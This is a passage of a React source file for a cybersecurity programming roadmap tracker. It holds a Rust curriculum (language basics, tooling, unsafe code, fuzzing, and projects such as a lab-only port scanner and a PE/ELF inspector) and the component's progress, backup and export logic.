  "stop": [
   "Macros beyond using derive",
   "Advanced async-runtime internals",
   "Embedded, WebAssembly, GUI and game development (see the optional Rust track in the main roadmap)",
   "Unsafe tricks beyond reading and FFI basics",
   "Type-level programming"
  ],
  "gate": "your repository with the four Rust projects.",
  "subs": [
   "A · The language",
   "B · Tools you will build with",
   "C · Unsafe, testing and supply chain",
   "D · Proof projects"
  ],
  "topics": [
   {
    "t": "Toolchain, Cargo and the basics",
    "sub": "A · The language",
    "d": 1,
    "why": "You must be fluent with Cargo to use any Rust security tool.",
    "learn": [
     [
      "Commands",
      "rustup (install, update, component add clippy rustfmt); cargo (new, init, build, run, check, test, fmt, clippy, doc, add, update, tree, audit)"
     ],
     [
      "Concepts",
      "crate and package; Cargo.toml ([dependencies], features, edition); Cargo.lock; crates.io; release vs debug builds"
     ],
     [
      "Syntax",
      "let, mut, shadowing, const; scalar types (i8 to i128, u8 to u128, isize, usize, f32, f64, bool, char); &str vs String; tuples; arrays; slices; Vec; if as an expression; loop, while, for; ranges; functions; println! and format!; `as` casts"
     ],
     [
      "Techniques",
      "read the compiler's error messages fully, because they suggest fixes; run clippy and fmt"
     ]
    ],
    "dep": "Done when: you can create a Cargo project, add a dependency, run clippy and fmt, and read a compiler error and fix it.",
    "r": "The Rust Programming Language",
    "u": "https://doc.rust-lang.org/book/",
    "more": [
     {
      "l": "The Cargo Book",
      "u": "https://doc.rust-lang.org/cargo/"
     },
     {
      "l": "Rust by Example",
      "u": "https://doc.rust-lang.org/rust-by-example/"
     },
     {
      "l": "Rustlings exercises (GitHub)",
      "u": "https://github.com/rust-lang/rustlings"
     }
    ],
    "video": [
     {
      "l": "Learn Rust Programming, complete course (freeCodeCamp, YouTube, 35 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-learn-rust-programming-complete-course-198989",
      "n": "Complete course"
     },
     {
      "l": "Rust for Beginners (Microsoft, 35 short videos, about 2.5 hours)",
      "u": "https://classcentral.com/course/youtube-rust-for-beginners-64301",
      "n": "A short, official-style intro"
     },
     {
      "l": "Rust Tutorial Full Course (YouTube)",
      "u": "https://classcentral.com/classroom/youtube-rust-tutorial-full-course-106187",
      "n": "Includes Cargo"
     }
    ]
   },
   {
    "t": "Ownership, borrowing and lifetimes",
    "sub": "A · The language",
    "d": 3,
    "why": "This is the memory-safety model that replaces C's manual management.",
    "learn": [
     [
      "Concepts",
      "ownership rules; move semantics; Copy vs Clone; borrowing with & and &mut (many shared or one mutable); slices; dangling references prevented at compile time; lifetimes (elision rules, explicit 'a on functions and structs); Drop; stack vs heap (Box<T>); Rc and Arc at concept level"
     ],
     [
      "Classes and types",
      "String, &str, Vec<T>, Box<T>, &[T]"
     ],
     [
      "Techniques",
      "fix \"borrowed value does not live long enough\", \"cannot borrow as mutable\" and \"use of moved value\"; clone only when needed; choose between returning owned and borrowed values"
     ]
    ],
    "dep": "Done when: you can explain why the borrow checker rejects three given snippets and fix each.",
    "r": "The Rust Book: understanding ownership",
    "u": "https://doc.rust-lang.org/book/ch04-00-understanding-ownership.html",
    "more": [
     {
      "l": "The Rust Book: lifetime syntax",
      "u": "https://doc.rust-lang.org/book/ch10-03-lifetime-syntax.html"
     },
     {
      "l": "Rustlings exercises (GitHub)",
      "u": "https://github.com/rust-lang/rustlings"
     }
    ],
    "video": [
     {
      "l": "Rust for Beginners (Microsoft, 35 short videos, about 2.5 hours)",
      "u": "https://classcentral.com/course/youtube-rust-for-beginners-64301",
      "n": "Ownership, borrowing and strings with demos"
     },
     {
      "l": "The Rust Book, video walk-through (YouTube series)",
      "u": "https://classcentral.com/classroom/youtube-the-rust-lang-book-64304",
      "n": "Understanding ownership"
     },
     {
      "l": "Rust Programming Course for Beginners (freeCodeCamp, about 14 hours, 41 parts)",
      "u": "https://www.freecodecamp.org/news/rust-programming-course-for-beginners/",
      "n": "Syntax and data types through lifetimes and closures"
     }
    ]
   },
   {
    "t": "Structs, enums, pattern matching and traits",
    "sub": "A · The language",
    "d": 2,
    "why": "Enums and match make parsers and state machines safe.",
    "learn": [
     [
      "Syntax",
      "struct (named, tuple, unit); impl blocks; associated functions and methods (&self, &mut self, self); enums with data; Option<T>; Result<T, E>; match; if let; while let; let-else; matches!; #[derive(Debug, Clone, PartialEq, Eq, Hash, Default)]; traits (definition, implementation, default methods); trait bounds; generics basics; impl Trait; dyn Trait (read)"
     ],
     [
      "Classes and types",
      "Display, From, Into, FromStr"
     ],
     [
      "Techniques",
      "model an event or IOC as a struct or enum; parse into it with FromStr; match every variant"
     ]
    ],
    "dep": "Done when: you can model a log line as a struct, implement FromStr for it, and handle every variant of an enum with match.",
    "r": "The Rust Book: structs",
    "u": "https://doc.rust-lang.org/book/ch05-00-structs.html",
    "more": [
     {
      "l": "The Rust Book: enums",
      "u": "https://doc.rust-lang.org/book/ch06-00-enums.html"
     },
     {
      "l": "The Rust Book: generics and traits",
      "u": "https://doc.rust-lang.org/book/ch10-00-generics.html"
     }
    ],
    "video": [
     {
      "l": "The Rust Book, video walk-through (YouTube series)",
      "u": "https://classcentral.com/classroom/youtube-the-rust-lang-book-64304",
      "n": "Structs, enums and pattern matching"
     },
     {
      "l": "Learn Rust Programming, complete course (freeCodeCamp, YouTube, 35 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-learn-rust-programming-complete-course-198989",
      "n": "Basics through ownership, traits, closures and iterators"
     }
    ]
   },
   {
    "t": "Error handling and modules",
    "sub": "A · The language",
    "d": 2,
    "why": "A parser that panics on malformed input is a denial-of-service bug.",
    "learn": [
     [
      "Concepts",
      "recoverable vs unrecoverable errors; panic! vs Result; the ? operator; propagating errors; Box<dyn Error>; custom error enums; From conversions; modules (mod, pub, use); crate layout (src/main.rs, src/lib.rs, src/bin/); visibility; unwrap and expect only in tests or provably impossible cases"
     ],
     [
      "Crates",
      "anyhow (Context, bail!, Result); thiserror (#[derive(Error)])"
     ],
     [
      "Techniques",
      "main returns Result; add context to errors; never unwrap on external input"
     ]
    ],
    "dep": "Done when: your tool returns clear errors for missing files and malformed lines instead of panicking.",
    "r": "The Rust Book: error handling",
    "u": "https://doc.rust-lang.org/book/ch09-00-error-handling.html",
    "more": [
     {
      "l": "anyhow",
      "u": "https://docs.rs/anyhow"
     },
     {
      "l": "thiserror",
      "u": "https://docs.rs/thiserror"
     }
    ],
    "video": [
     {
      "l": "Rust Tutorial Full Course (YouTube)",
      "u": "https://classcentral.com/classroom/youtube-rust-tutorial-full-course-106187",
      "n": "Modules, error handling and Result"
     },
     {
      "l": "The Rust Book, video walk-through (YouTube series)",
      "u": "https://classcentral.com/classroom/youtube-the-rust-lang-book-64304",
      "n": "The module system"
     }
    ]
   },
   {
    "t": "Collections, iterators, closures and strings",
    "sub": "A · The language",
    "d": 2,
    "why": "Everything you build processes collections of text and bytes.",
    "learn": [
     [
      "Classes and types",
      "Vec, VecDeque, HashMap, HashSet, BTreeMap, BinaryHeap, String"
     ],
     [
      "Methods",
      "HashMap entry API (or_insert, or_default, and_modify); str split, split_whitespace, lines, trim, parse::<T>(), contains, starts_with, find, replace, chars, bytes, to_lowercase, as_bytes; String::from_utf8 and from_utf8_lossy; slices (windows, chunks, iter, sort, sort_by_key, binary_search, contains); iterator adapters (map, filter, filter_map, flat_map, enumerate, zip, take, skip, rev, fold, sum, count, min, max, any, all, find, position, collect, peekable, chain)"
     ],
     [
      "Concepts",
      "closures (Fn, FnMut, FnOnce, move)"
     ],
     [
      "Techniques",
      "count occurrences with the entry API; top-N with sort_by; stream lines with BufRead::lines; avoid collecting a huge file into memory"
     ]
    ],
    "dep": "Done when: you can write a log parser that counts failed logins per IP with HashMap's entry API and prints the top 10.",
    "r": "The Rust Book: common collections",
    "u": "https://doc.rust-lang.org/book/ch08-00-common-collections.html",
    "more": [
     {
      "l": "std::collections",
      "u": "https://doc.rust-lang.org/std/collections/"
     },
     {
      "l": "std::iter",
      "u": "https://doc.rust-lang.org/std/iter/"
     }
    ],
    "video": [
     {
      "l": "Learn Rust Programming, complete course (freeCodeCamp, YouTube, 35 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-learn-rust-programming-complete-course-198989",
      "n": "Closures and iterators"
     },
     {
      "l": "Rust Tutorial Full Course (YouTube)",
      "u": "https://classcentral.com/classroom/youtube-rust-tutorial-full-course-106187",
      "n": "Hash maps and iterators"
     }
    ]
   },
   {
    "t": "Files, command-line tools and data crates",
    "sub": "B · Tools you will build with",
    "d": 2,
    "why": "These crates are the standard kit for security tools in Rust.",
    "learn": [
     [
      "Libraries",
      "std::fs (read_to_string, read, write, File, OpenOptions, metadata, read_dir); std::io (Read, Write, BufRead, BufReader, BufWriter, stdin, stdout, stderr); std::path (Path, PathBuf, join, extension, file_name, canonicalize); std::env (args, var); std::process (Command, exit, ExitCode)"
     ],
     [
      "Crates",
      "clap (derive Parser, Subcommand, #[arg(short, long, default_value)]); serde with serde_json (Serialize, Deserialize, #[serde(rename, default, skip)]); csv (Reader, Writer); regex (Regex::new, is_match, captures, find_iter, replace_all, RegexSet; linear-time matching); chrono or time (DateTime<Utc>, parse_from_rfc3339, timestamp); walkdir; log with env_logger; sha2 or blake3 with hex; base64; rayon (par_iter basics)"
     ],
     [
      "Techniques",
      "build a CLI with subcommands and JSON output; parse timestamps to UTC; hash files in a streaming way"
     ]
    ],
    "dep": "Done when: you have a CLI that takes a path, walks it with walkdir, hashes files with sha2 in a streaming way, and prints JSON.",
    "r": "Rust Cookbook",
    "u": "https://rust-lang-nursery.github.io/rust-cookbook/",
    "more": [
     {
      "l": "clap",
      "u": "https://docs.rs/clap"
     },
     {
      "l": "serde",
      "u": "https://serde.rs/"
     },
     {
      "l": "regex",
      "u": "https://docs.rs/regex"
     },
     {
      "l": "walkdir",
      "u": "https://docs.rs/walkdir"
     },
     {
      "l": "sha2",
      "u": "https://docs.rs/sha2"
     }
    ],
    "video": [
     {
      "l": "Rust Tutorial Full Course (YouTube)",
      "u": "https://classcentral.com/classroom/youtube-rust-tutorial-full-course-106187",
      "n": "File I/O and ErrorKind"
     }
    ]
   },
   {
    "t": "Networking and concurrency",
    "sub": "B · Tools you will build with",
    "d": 3,
    "why": "Scanners, agents and servers need correct concurrency, and Rust makes data races compile errors.",
    "learn": [
     [
      "Libraries",
      "std::net (TcpStream, TcpListener, UdpSocket, SocketAddr, IpAddr, ToSocketAddrs); std::thread (spawn, join, scope); std::sync (Arc, Mutex, RwLock, mpsc channels, atomics, Condvar); set_read_timeout and set_nonblocking"
     ],
     [
      "Crates",
      "tokio (#[tokio::main], async and await, spawn, TcpStream, TcpListener, time::timeout, sync::Semaphore, mpsc, select!, JoinSet); reqwest (blocking and async Client, get, post, headers, json, timeout); rayon (par_iter)"
     ],
     [
      "Concepts",
      "Send and Sync; Arc<Mutex<T>>; deadlock avoidance; data races prevented at compile time; futures are lazy; bounded concurrency; timeouts"
     ],
     [
      "Techniques",
      "concurrent connect scan with a Semaphore and a timeout; a thread pool for hashing; a simple TCP echo server"
     ]
    ],
    "dep": "Done when: you can write an async TCP connect scanner with a concurrency limit and a per-connection timeout (lab only) and a threaded file hasher, and explain what Send and Sync mean.",
    "r": "Tokio tutorial",
    "u": "https://tokio.rs/tokio/tutorial",
    "more": [
     {
      "l": "The Rust Book: concurrency",
      "u": "https://doc.rust-lang.org/book/ch16-00-concurrency.html"
     },
     {
      "l": "reqwest",
      "u": "https://docs.rs/reqwest"
     },
     {
      "l": "rayon",
      "u": "https://docs.rs/rayon"
     }
    ],
    "video": [
     {
      "l": "Intro to Rust (YouTube, about 12 hours)",
      "u": "https://classcentral.com/classroom/youtube-intro-to-rust-64302",
      "n": "Includes async/await with a web crawler"
     }
    ]
   },
   {
    "t": "Parsing binary data and cryptography crates",
    "sub": "B · Tools you will build with",
    "d": 3,
    "why": "Tools that parse hostile input are exactly where Rust's safety pays off.",
    "learn": [
     [
      "Crates",
      "byteorder (ReadBytesExt, LittleEndian, BigEndian); nom (tag, take, le_u32, be_u16, many0, map, IResult); goblin (Object::parse, PE, Elf, sections, imports, exports); hex; base64; sha2; hmac; RustCrypto AEADs (aes-gcm, chacha20poly1305); argon2 or pbkdf2; rand (OsRng); zeroize; subtle (constant-time comparison)"
     ],
     [
      "Concepts",
      "bounds-checked slice parsing; endianness; never panic on malformed input; constant-time comparison; authenticated encryption; key and nonce management"
     ],
     [
      "Techniques",
      "parse a PE or ELF header with goblin; write a small nom parser for a custom packet; encrypt and decrypt with AES-GCM using a random nonce"
     ]
    ],
    "dep": "Done when: you can print the sections and imports of a PE or ELF file with goblin, and parse a custom 12-byte packet with nom without a panic on fuzzed input.",
    "r": "goblin",
    "u": "https://docs.rs/goblin",
    "more": [
     {
      "l": "nom",
      "u": "https://docs.rs/nom"
     },
     {
      "l": "byteorder",
      "u": "https://docs.rs/byteorder"
     },
     {
      "l": "RustCrypto (GitHub organization)",
      "u": "https://github.com/RustCrypto"
     }
    ],
    "video": []
   },
   {
    "t": "Unsafe Rust and FFI — enough to read it and know where bugs hide",
    "sub": "C · Unsafe, testing and supply chain",
    "d": 3,
    "why": "Memory-safety bugs in Rust live in unsafe code and FFI, and malware and security tools use both.",
    "learn": [
     [
      "Concepts",
      "what unsafe allows (dereferencing raw pointers, calling unsafe functions, accessing mutable statics, implementing unsafe traits, accessing unions); safe abstractions over unsafe code; undefined behavior; FFI (extern \"C\", #[repr(C)], CString and CStr, the libc crate); transmute and why to avoid it; std::mem (swap, replace, take); #[no_mangle]"
     ],
     [
      "Tools",
      "cargo-geiger (counts unsafe), Miri (detects undefined behavior), cargo-audit"
     ],
     [
      "Techniques",
      "find every unsafe block in a dependency; call a libc function through FFI; explain why a given unsafe block is or is not sound"
     ]
    ],
    "dep": "Done when: you can call `getpid` through libc FFI, list the unsafe blocks in a small crate, and explain one soundness rule.",
    "r": "The Rustonomicon",
    "u": "https://doc.rust-lang.org/nomicon/",
    "more": [
     {
      "l": "The Rust Book: unsafe Rust",
      "u": "https://doc.rust-lang.org/book/ch19-01-unsafe-rust.html"
     },
     {
      "l": "cargo-geiger (GitHub)",
      "u": "https://github.com/geiger-rs/cargo-geiger"
     },
     {
      "l": "Miri (GitHub)",
      "u": "https://github.com/rust-lang/miri"
     }
    ],
    "video": []
   },
   {
    "t": "Testing, fuzzing and supply-chain checks",
    "sub": "C · Unsafe, testing and supply chain",
    "d": 3,
    "why": "Crates are a supply-chain risk, and parsers must be fuzzed.",
    "learn": [
     [
      "Commands",
      "cargo test (unit tests with #[test], integration tests in tests/, doc tests, #[should_panic], assert!, assert_eq!); cargo fuzz (fuzz_target!); cargo audit; cargo deny; cargo clippy -D warnings; cargo fmt; cargo tree"
     ],
     [
      "Crates",
      "proptest (read)"
     ],
     [
      "Concepts",
      "dependency trust; typosquatting; build.rs and proc-macros run code at build time; pinning with Cargo.lock; minimal dependencies"
     ],
     [
      "Techniques",
      "write tests for parsers with malformed input; run a short fuzz session; audit and prune dependencies"
     ]
    ],
    "dep": "Done when: your parser has tests, a short cargo-fuzz run found no crashes (or you fixed them), and cargo audit is clean.",
    "r": "The Rust Fuzz Book",
    "u": "https://rust-fuzz.github.io/book/",
    "more": [
     {
      "l": "RustSec advisory database",
      "u": "https://rustsec.org/"
     },
     {
      "l": "The Rust Book: testing",
      "u": "https://doc.rust-lang.org/book/ch11-00-testing.html"
     },
     {
      "l": "cargo-fuzz (GitHub)",
      "u": "https://github.com/rust-fuzz/cargo-fuzz"
     },
     {
      "l": "cargo-deny (GitHub)",
      "u": "https://github.com/EmbarkStudios/cargo-deny"
     }
    ],
    "video": [
     {
      "l": "Intro to Rust (YouTube, about 12 hours)",
      "u": "https://classcentral.com/classroom/youtube-intro-to-rust-64302",
      "n": "Testing and test-driven development"
     }
    ]
   },
   {
    "t": "Project: log parser CLI",
    "sub": "D · Proof projects",
    "d": 2,
    "why": "It proves Rust fluency on the most common security-tool task.",
    "learn": [
     [
      "Techniques",
      "clap for arguments; regex for extraction; serde_json for output; HashMap entry API for counts; streaming reads; error handling with anyhow; tests with malformed lines"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, sample input and output, and tests.",
    "r": "Rust Cookbook",
    "u": "https://rust-lang-nursery.github.io/rust-cookbook/",
    "more": [
     {
      "l": "clap",
      "u": "https://docs.rs/clap"
     }
    ],
    "video": []
   },
   {
    "t": "Project: concurrent file hasher and duplicate finder",
    "sub": "D · Proof projects",
    "d": 2,
    "why": "It proves walkdir, hashing, parallelism and memory-safe file handling.",
    "learn": [
     [
      "Techniques",
      "walk a tree; stream SHA-256 per file; rayon for parallelism; group by hash; skip symlinks; JSON output"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, and a benchmark note comparing it with a single-threaded run.",
    "r": "rayon",
    "u": "https://docs.rs/rayon",
    "more": [
     {
      "l": "walkdir",
      "u": "https://docs.rs/walkdir"
     }
    ],
    "video": []
   },
   {
    "t": "Project: async TCP port scanner (lab only)",
    "sub": "D · Proof projects",
    "d": 3,
    "why": "It proves tokio, timeouts and bounded concurrency.",
    "learn": [
     [
      "Techniques",
      "tokio with a Semaphore; per-connection timeout; allow-listed target ranges; JSON output; a README that states lab-only use"
     ]
    ],
    "dep": "Done when: your repository has the scanner, a configurable rate limit, and tests for address parsing.",
    "r": "Tokio tutorial",
    "u": "https://tokio.rs/tokio/tutorial",
    "more": [
     {
      "l": "The Rust Book: concurrency",
      "u": "https://doc.rust-lang.org/book/ch16-00-concurrency.html"
     }
    ],
    "video": [
     {
      "l": "Intro to Rust (YouTube, about 12 hours)",
      "u": "https://classcentral.com/classroom/youtube-intro-to-rust-64302",
      "n": "Async/await"
     }
    ]
   },
   {
    "t": "Project: PE and ELF inspector",
    "sub": "D · Proof projects",
    "d": 3,
    "why": "It proves binary parsing with goblin, which ties Rust to malware triage.",
    "learn": [
     [
      "Techniques",
      "goblin Object::parse; print sections with sizes; list imports and exports; compute section entropy; handle malformed files without panicking; a short fuzz run"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, benign sample files, and a fuzzing note.",
    "r": "goblin",
    "u": "https://docs.rs/goblin",
    "more": [
     {
      "l": "The Rust Fuzz Book",
      "u": "https://rust-fuzz.github.io/book/"
     }
    ],
    "video": []
   }
  ],
  "guide": "Pick one course and finish it. The lightest path is Microsoft's Rust for Beginners plus the Rust Book video walk-through. The fuller path is freeCodeCamp's 35-part course. Keep the Rust Book and Rust by Example open as reference, then build the four projects.",
  "courses": [
   {
    "l": "Learn Rust Programming, complete course (freeCodeCamp, YouTube, 35 parts)",
    "u": "https://classcentral.com/classroom/freecodecamp-learn-rust-programming-complete-course-198989",
    "n": "Basics through ownership, traits, closures and iterators"
   },
   {
    "l": "Rust Programming Course for Beginners (freeCodeCamp, about 14 hours, 41 parts)",
    "u": "https://www.freecodecamp.org/news/rust-programming-course-for-beginners/",
    "n": "Syntax and data types through lifetimes and closures"
   },
   {
    "l": "Rust for Beginners (Microsoft, 35 short videos, about 2.5 hours)",
    "u": "https://classcentral.com/course/youtube-rust-for-beginners-64301",
    "n": "Includes ownership, borrowing and strings, with demos"
   },
   {
    "l": "The Rust Book, video walk-through (YouTube series)",
    "u": "https://classcentral.com/classroom/youtube-the-rust-lang-book-64304",
    "n": "Getting started, common concepts, ownership, structs, enums and pattern matching, modules"
   },
   {
    "l": "Rust Tutorial Full Course (YouTube)",
    "u": "https://classcentral.com/classroom/youtube-rust-tutorial-full-course-106187",
    "n": "Cargo, ownership, hash maps, structs, traits, modules, error handling, file I/O, Result, iterators"
   },
   {
    "l": "Intro to Rust (YouTube, about 12 hours)",
    "u": "https://classcentral.com/classroom/youtube-intro-to-rust-64302",
    "n": "Setup and primitives through async/await, memory management and testing"
   },
   {
    "l": "Best free Rust courses (Class Central guide, includes Google's Comprehensive Rust)",
    "u": "https://classcentral.com/report/?p=81388",
    "n": "A comparison of free Rust courses by level and workload"
   }
  ]
 }
];

const ORDER = [1, 2, 3, 4, 5, 6, 7];
const STORAGE_KEY = "programming-roadmap-state";

const LEVELS = [
  { name: "Level 1 · Read", text: "You can read unfamiliar code, say what it does and where it is unsafe, make small edits, and compile and run it. You do not need to write programs from scratch." },
  { name: "Level 2 · Write", text: "You can write programs or scripts of up to a few hundred lines yourself, looking up exact names in the docs." },
  { name: "Level 3 · Build", text: "You can design, test, document and ship a command-line tool that others can run, with error handling and no unsafe shortcuts." },
];

const DIFF = {
  1: { label: "Easy", color: "#4ade80" },
  2: { label: "Medium", color: "#e0b84a" },
  3: { label: "Hard", color: "#e0824a" },
};

const phaseById = (id) => PHASES.find((p) => p.id === id);
const stepLabel = (phase) => `STEP ${ORDER.indexOf(phase.id) + 1} · ${phase.code}`;
const gateOk = (gates, id) => /^https?:\/\/\S+$/.test(String((gates || {})[id] || "").trim());
const todayStr = () => new Date().toISOString().slice(0, 10);
const dayMs = 86400000;

function orderedTopics(phase) {
  const all = phase.topics.map((topic, idx) => ({ topic, idx }));
  if (!phase.subs) return all.map((x) => ({ ...x, subName: null }));
  const out = [];
  phase.subs.forEach((name) => {
    all.filter((x) => x.topic.sub === name).forEach((x, k) => out.push({ ...x, subName: k === 0 ? name : null }));
  });
  return out;
}

function subProgress(phase, name, checked) {
  let done = 0, total = 0;
  phase.topics.forEach((t, i) => {
    if (t.sub === name) { total++; if (checked[`${phase.id}-${i}`]) done++; }
  });
  return `${done}/${total}`;
}

function DifficultyMeter({ level }) {
  const d = DIFF[level] || DIFF[1];
  return (
    <div className="flex items-center gap-1.5 shrink-0" title={d.label}>
      <div className="flex gap-0.5">
        {[1, 2, 3].map((i) => (
          <div key={i} className="w-1.5 h-3 rounded-sm" style={{ backgroundColor: i <= level ? d.color : "#1e2b22" }} />
        ))}
      </div>
      <span className="text-xs" style={{ color: d.color }}>{d.label}</span>
    </div>
  );
}

function faviconUrl(url) {
  try {
    return `https://www.google.com/s2/favicons?domain=${new URL(url).hostname}&sz=32`;
  } catch (e) {
    return null;
  }
}

function ResourceLink({ label, url, primary }) {
  const fav = faviconUrl(url);
  return (
    <a
      href={url}
      target="_blank"
      rel="noopener noreferrer"
      onClick={(e) => e.stopPropagation()}
      className={`flex items-center gap-1.5 text-xs hover:underline underline-offset-2 ${primary ? "text-[#4ade80] hover:text-[#7ef0a5]" : "text-[#8a9b8a] hover:text-[#d8e4d8]"}`}
    >
      {fav ? <img src={fav} alt="" width={12} height={12} className="rounded-sm" /> : <ExternalLink size={11} />}
      <span>{label}</span>
    </a>
  );
}

function LearnBlock({ learn }) {
  return (
    <div className="mt-2 p-3 rounded border border-[#1e2b22] bg-[#0a120c] space-y-1.5">
      <div className="text-xs tracking-widest text-[#4ade80]">WHAT TO LEARN</div>
      {learn.map(([label, text], i) => (
        <div key={i} className="text-xs leading-relaxed">
          <span className="text-[#e0b84a]">{label}: </span>
          <span className="text-[#c8d4c8]">{text}</span>
        </div>
      ))}
    </div>
  );
}

export default function ProgrammingRoadmap() {
  const [checked, setChecked] = useState({});
  const [notes, setNotes] = useState({});
  const [gates, setGates] = useState({});
  const [logEntries, setLogEntries] = useState([]);
  const [activityDates, setActivityDates] = useState({});
  const [expanded, setExpanded] = useState({ 1: true });
  const [openNote, setOpenNote] = useState(null);
  const [openLearn, setOpenLearn] = useState({});
  const [showAll, setShowAll] = useState(false);
  const [focus, setFocus] = useState(false);
  const [logDraft, setLogDraft] = useState("");
  const [msg, setMsg] = useState("");
  const [loaded, setLoaded] = useState(false);
  const phaseRefs = useRef({});
  const fileRef = useRef(null);

  useEffect(() => {
    (async () => {
      try {
        const r = await window.storage.get(STORAGE_KEY);
        if (r && r.value) {
          const s = JSON.parse(r.value);
          setChecked(s.checked || {});
          setNotes(s.notes || {});
          setGates(s.gates || {});
          setLogEntries(s.logEntries || []);
          setActivityDates(s.activityDates || {});
        }
      } catch (e) {
        // first visit or storage unavailable: start empty
      }
      setLoaded(true);
    })();
  }, []);

  useEffect(() => {
    if (!loaded) return;
    (async () => {
      try {
        await window.storage.set(STORAGE_KEY, JSON.stringify({ checked, notes, gates, logEntries, activityDates }));
      } catch (e) {
        // saving is best-effort
      }
    })();
  }, [checked, notes, gates, logEntries, activityDates, loaded]);

  const markActivityToday = () => setActivityDates((prev) => ({ ...prev, [todayStr()]: true }));

  const toggleItem = (phaseId, idx) => {
    const key = `${phaseId}-${idx}`;
    setChecked((prev) => {
      const next = { ...prev, [key]: !prev[key] };
      if (!next[key]) delete next[key];
      return next;
    });
    if (!checked[key]) markActivityToday();
  };

  const phaseProgress = (phase) => {
    const total = phase.topics.length;
    const done = phase.topics.filter((_, i) => checked[`${phase.id}-${i}`]).length;
    return { done, total, pct: total ? Math.round((done / total) * 100) : 0 };
  };

  const overall = (() => {
    let done = 0, total = 0;
    PHASES.forEach((p) => {
      total += p.topics.length;
      p.topics.forEach((_, i) => { if (checked[`${p.id}-${i}`]) done++; });
    });
    return { done, total, pct: total ? Math.round((done / total) * 100) : 0 };
  })();

  const streak = (() => {
    let count = 0;
    let t = Date.now();
    if (!activityDates[new Date(t).toISOString().slice(0, 10)]) t -= dayMs;
    while (activityDates[new Date(t).toISOString().slice(0, 10)]) { count++; t -= dayMs; }
    return count;
  })();

  const nextTask = (() => {
    for (const id of ORDER) {
      const phase = phaseById(id);
      for (const { topic, idx } of orderedTopics(phase)) {
        if (!checked[`${phase.id}-${idx}`]) return { phase, idx, topic };
      }
    }
    return null;
  })();

  const jumpToNextTask = () => {
    if (!nextTask) return;
    setExpanded((prev) => ({ ...prev, [nextTask.phase.id]: true }));
    setTimeout(() => {
      const el = phaseRefs.current[nextTask.phase.id];
      if (el) el.scrollIntoView({ behavior: "smooth", block: "start" });
    }, 80);
  };

  const gatesPassed = ORDER.filter((id) => gateOk(gates, id)).length;

  const addLogEntry = () => {
    const text = logDraft.trim();
    if (!text) return;
    setLogEntries((prev) => [{ id: Date.now(), date: todayStr(), text }, ...prev]);
    setLogDraft("");
    markActivityToday();
  };

  const exportProgress = () => {
    const lines = [];
    lines.push("PROGRAMMING FOR CYBERSECURITY: PROGRESS");
    lines.push(`Exported: ${todayStr()}`);
    lines.push(`Overall: ${overall.done}/${overall.total} topics (${overall.pct}%) · gates passed: ${gatesPassed}/${ORDER.length}`);
    ORDER.map(phaseById).forEach((phase) => {
      const prog = phaseProgress(phase);
      lines.push("");
      lines.push(`${stepLabel(phase)} — ${phase.title} (${phase.level}) ${prog.done}/${prog.total} ${gateOk(gates, phase.id) ? "[gate passed: " + gates[phase.id] + "]" : "[gate not passed]"}`);
      phase.topics.forEach((topic, i) => {
        const key = `${phase.id}-${i}`;
        lines.push(`  ${checked[key] ? "[x]" : "[ ]"} ${topic.t}`);
        if (notes[key]) lines.push(`      note: ${notes[key]}`);
      });
    });
    const blob = new Blob([lines.join("\n")], { type: "text/plain" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `programming-roadmap-progress-${todayStr()}.txt`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  const exportBackup = () => {
    const data = { version: 1, checked, notes, gates, logEntries, activityDates };
    const blob = new Blob([JSON.stringify(data, null, 2)], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `programming-roadmap-backup-${todayStr()}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
    setMsg("Backup downloaded.");
  };

  const importBackup = (e) => {
    const f = e.target.files && e.target.files[0];
    if (!f) return;
    const reader = new FileReader();
    reader.onload = () => {
      try {
        const d = JSON.parse(String(reader.result));
        if (!d || typeof d !== "object" || !d.checked) throw new Error("not a backup");
        setChecked(d.checked || {});
        setNotes(d.notes || {});
        setGates(d.gates || {});
        setLogEntries(d.logEntries || []);
        setActivityDates(d.activityDates || {});
        setMsg("Backup restored.");
      } catch (err) {
        setMsg("That file is not a valid backup.");
      }
    };
    reader.readAsText(f);
    e.target.value = "";
  };

  return (
    <div className="min-h-screen bg-[#0a0e0c] text-[#d8e4d8] font-mono">
      <div className="max-w-3xl mx-auto px-5 py-10">
        <div className="mb-8">
          <div className="flex items-center justify-between mb-3">
            <div className="flex items-center gap-2 text-[#4ade80] text-xs tracking-widest">
              <Terminal size={14} />
              <span>CODE_FOR_SECURITY // LONG GAME</span>
            </div>
            <div className="flex items-center gap-2">
              <button onClick={exportProgress} className="flex items-center gap-1.5 text-xs text-[#5a6b5a] hover:text-[#4ade80] border border-[#1e2b22] hover:border-[#2a4a32] rounded px-2.5 py-1.5 transition-colors">
                <Download size={12} />
                <span className="hidden sm:inline">Export text</span>
              </button>
              <button onClick={exportBackup} className="text-xs text-[#5a6b5a] hover:text-[#4ade80] border border-[#1e2b22] hover:border-[#2a4a32] rounded px-2.5 py-1.5 transition-colors">Backup</button>
              <button onClick={() => fileRef.current && fileRef.current.click()} className="text-xs text-[#5a6b5a] hover:text-[#4ade80] border border-[#1e2b22] hover:border-[#2a4a32] rounded px-2.5 py-1.5 transition-colors">Restore</button>
              <input ref={fileRef} type="file" accept="application/json" onChange={importBackup} className="hidden" />
            </div>
          </div>
          <h1 className="text-3xl font-bold text-[#e8f0e8] leading-tight">Programming for Cybersecurity</h1>
          <p className="text-sm text-[#8a9b8a] mt-2 leading-relaxed">
            Python, Bash, PowerShell, C, C++ and Rust: exactly what to learn in each, why a security person needs it, and where to stop. No deadline. Every link is free.
          </p>
          <div className="mt-5 flex items-center gap-4">
            <div className="flex-1">
              <div className="flex items-center justify-between text-xs text-[#5a6b5a] mb-1.5">
                <span>OVERALL PROGRESS</span>
                <span>{overall.done}/{overall.total} topics · {overall.pct}%</span>
              </div>
              <div className="h-1.5 bg-[#151d17] rounded-full overflow-hidden">
